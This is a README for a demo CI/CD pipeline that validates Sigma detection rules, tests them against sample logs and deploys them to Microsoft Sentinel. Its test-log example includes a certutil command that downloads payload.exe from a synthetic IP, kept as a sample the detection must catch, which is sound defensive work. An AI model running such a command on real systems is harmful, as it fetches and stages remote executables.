# Detection-as-Code Demo: Sigma to Microsoft Sentinel

A demo CI/CD pipeline for detection rules. Rules are written once in
[Sigma](https://sigmahq.io/), validated on every pull request, and deployed to
Microsoft Sentinel as Scheduled analytics rules when merged to `main`.

## How it works

```
 Pull request ──► Detection CI ──► review + merge ──► Detection CD
                  lint YAML                           build KQL payloads
                  check Sigma syntax                  (approval gate)
                  check metadata and naming           live query and volume check
                  check fields against schema         deploy to Sentinel
                  test against sample logs            notify on failure
                  convert to KQL
                  schedule load + ATT&CK coverage
```

| Stage | Workflow | Trigger | What it does |
|---|---|---|---|
| CI | `.github/workflows/ci.yml` | Pull request | Lints, validates metadata and fields, tests each rule against sample logs, converts it to KQL, and attaches the KQL and the ATT&CK coverage report as an artifact |
| CD build | `.github/workflows/cd.yml` | Push to `main` | Rebuilds the Sentinel payloads from the merged rules |
| CD deploy | `.github/workflows/cd.yml` | Push to `main`, once enabled | Logs in to Azure with OIDC, optionally runs each query in the workspace to check it and estimate alert volume, then creates or updates each rule |
| Notify | `.github/workflows/cd.yml` | CD failure, once enabled | Posts the failed run to Slack |

The deploy job is **skipped by default**, so the demo runs without an Azure
subscription. Enable it with the steps under [Connect to Sentinel](#connect-to-sentinel).

## Repository layout

```
rules/windows/            Sigma rules, one file per detection
tests/windows/            Sample logs, one .jsonl file per rule
scripts/test_rules.py     Runs each rule against its sample logs
scripts/sentinel.py       Sigma to KQL conversion and Sentinel payload mapping
scripts/validate_metadata.py   CI gate for required fields, naming, ATT&CK tags and schedule settings
scripts/validate_fields.py     CI gate for fields used by rules and test logs
scripts/report.py         Schedule load, ATT&CK coverage and data source inventory
scripts/simulate_volume.py     Live query check and alert volume estimate (optional)
scripts/deploy.py         Dry-run build, or deployment to Sentinel
schemas/                  Fields each log source provides, one file per log source
.github/workflows/        CI and CD pipelines
.github/CODEOWNERS        Required reviewers for rules and pipeline code
```

## Add a detection

1. Create a branch and add a Sigma file under `rules/`.
2. Give it a new UUID in `id` (`python -c "import uuid; print(uuid.uuid4())"`).
   The UUID becomes the Sentinel rule ID, so later edits update the same rule.
3. Include one ATT&CK tactic tag and one technique tag, for example
   `attack.execution` and `attack.t1059.001`.
4. Add a test log at the same path under `tests/` (see [Test logs](#test-logs)).
5. Optional: add a `sentinel:` block to change the schedule (see [Per-rule settings](#per-rule-settings)).
6. Open a pull request. CI must pass before merge.

Naming rules checked by CI: file names are lowercase words joined by
underscores, process-creation rules start with `proc_creation_`, the folder
under `rules/` matches the rule's `logsource.product`, and titles are unique.

## Per-rule settings

Every rule runs hourly over the last hour unless it says otherwise. To override
that, add a `sentinel:` block to the Sigma file. All four keys are optional:

```yaml
sentinel:
  enabled: true            # false deploys the rule switched off
  query_frequency: PT15M   # how often the rule runs
  query_period: PT15M      # how far back each run looks
  trigger_threshold: 0     # alert when the result count is greater than this
```

CI enforces Sentinel's scheduling limits: both durations must be between 5
minutes and 14 days, and the lookback must be at least the frequency. The four
recovery-inhibition rules (ATT&CK T1490) run every 15 minutes as an example.

## Field schemas

`schemas/` lists the fields each log source provides. `validate_fields.py` fails
a rule that filters on a field outside its schema, and fails a test log that
contains one. The second check matters: a misspelled field in a `no_match`
event would otherwise pass for the wrong reason. To support a new log source,
add a schema file with its `product`, `category` and `fields`.

## Coverage report

Each CI and CD run writes two files into the `sentinel-rules` artifact and shows
the first on the run page:

- `coverage.md`: rules per ATT&CK tactic and technique, schedule load (rule
  count against the 512 enabled-rule workspace limit, query runs per day) and
  the log sources the rules depend on.
- `attack_navigator_layer.json`: open it in the
  [ATT&CK Navigator](https://mitre-attack.github.io/attack-navigator/) for a
  coverage heat map.

## Test logs

Every rule has a log file with the same name under `tests/`, for example
`rules/windows/proc_creation_certutil_download.yml` is tested by
`tests/windows/proc_creation_certutil_download.jsonl`. Each line is one
process-creation event using Sigma field names (`Image`, `CommandLine`,
`ParentImage`), which are the Sysmon Event ID 1 field names:

```json
{"_expect": "match", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://198.51.100.23/payload.exe C:\\Users\\Public\\p.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe"}
{"_expect": "no_match", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -hashfile C:\\Temp\\setup.msi SHA256", "ParentImage": "C:\\Windows\\explorer.exe"}
```

- `"_expect": "match"` is malicious activity the rule must detect.
- `"_expect": "no_match"` is a benign look-alike the rule must ignore, usually
  the same binary with normal arguments.

CI fails if a rule has no log file, if a log lacks either kind of event, if a
`match` event is missed, or if a `no_match` event fires. All hosts, users, IP
addresses and domains in the logs are synthetic.

The tests evaluate the Sigma logic with a small matcher in
`scripts/test_rules.py`. They prove the rule logic is right; they do not run
the converted KQL in Sentinel, so field-mapping problems in a real workspace
still need a check there.

## Run locally

```bash
pip install -r requirements.txt
yamllint rules/
sigma check --fail-on-issues -x attacktag -x d3_fendtag rules/
python scripts/validate_metadata.py
python scripts/validate_fields.py
python scripts/test_rules.py
python scripts/deploy.py --dry-run        # writes build/*.kql and build/*.json
python scripts/report.py                  # writes build/coverage.md and the Navigator layer
```

## Connect to Sentinel

1. In Microsoft Entra ID, create an App Registration and add a **federated
   credential** for this repository with entity type *Environment* and the
   name `production`.
2. Give the app the **Microsoft Sentinel Contributor** role on the resource
   group that holds the Sentinel workspace.
3. In the repository settings, add these **secrets**: `AZURE_CLIENT_ID`,
   `AZURE_TENANT_ID`, `AZURE_SUBSCRIPTION_ID`, `SENTINEL_RG`, `SENTINEL_WORKSPACE`.
4. Add the repository **variable** `SENTINEL_DEPLOY` with the value `true`.
5. Optional: create the `production` environment with a required reviewer to
   add a manual approval before each deployment.

Use a test workspace first. The deploy path has been built to the Sentinel
REST API specification but has not been run against a live workspace.

### Live query and volume check (optional)

Before deploying, the pipeline can run every converted query in the workspace
over the past days. This catches a query the workspace rejects (KQL error,
missing table or column) and shows how many alerts each rule would have raised.

1. Add the secret `SENTINEL_WORKSPACE_ID` with the workspace GUID (the
   *Workspace ID* on the Log Analytics workspace overview page).
2. Optional: set the variable `VOLUME_MAX_PER_DAY` to fail any rule that
   averages more hits per day than that number. Without it the check only reports.
3. Optional: set `VOLUME_LOOKBACK_DAYS` (default 7).

The app registration must be allowed to query the workspace; if the step
returns 403, give it the **Log Analytics Reader** role. Like the deploy path,
this check has not been run against a live workspace.

### Failure notifications (optional)

Add the secret `SLACK_WEBHOOK_URL` with a Slack incoming-webhook URL. A failed
CD run then posts a link to the run in that channel.

## Configuration

| Setting | Where | Default | Purpose |
|---|---|---|---|
| `SIGMA_PIPELINE` | Repository variable | `azure_monitor` | `azure_monitor` targets native tables such as `SecurityEvent`; `sentinel_asim` targets ASIM parsers such as `imProcessCreate` |
| Schedule | `scripts/sentinel.py`, or a rule's `sentinel:` block | Every 1 hour, 1 hour lookback | Default for every rule without its own setting |
| `VOLUME_MAX_PER_DAY` | Repository variable | Not set (report only) | Fails the live check for a rule above this many hits per day |
| `VOLUME_LOOKBACK_DAYS` | Repository variable | `7` | Days of history the live check searches |
| API version | `scripts/deploy.py` | `2025-09-01` | Sentinel alert rules API |

## Known limits

- Both conversion pipelines are pre-release in the Kusto backend, so some
  Sigma rules will need field fixes. CI shows the failure before merge.
- The `azure_monitor` conversion does not add an `EventID == 4688` filter to
  process-creation rules; add one if the query needs to be narrower.
- Deleting a rule file does not delete the rule from Sentinel.
- Package versions in `requirements.txt` are pinned as a set. Newer pySigma
  releases are incompatible with the Kusto backend.

## Controls this pipeline gives you

- **Change record:** Git history shows who changed each rule, who approved it and when it shipped.
- **Segregation of duties:** CODEOWNERS review plus branch protection on `main`.
- **No stored credentials:** Azure login uses OIDC federation.
- **Rollback:** revert the commit and the pipeline redeploys the previous version.
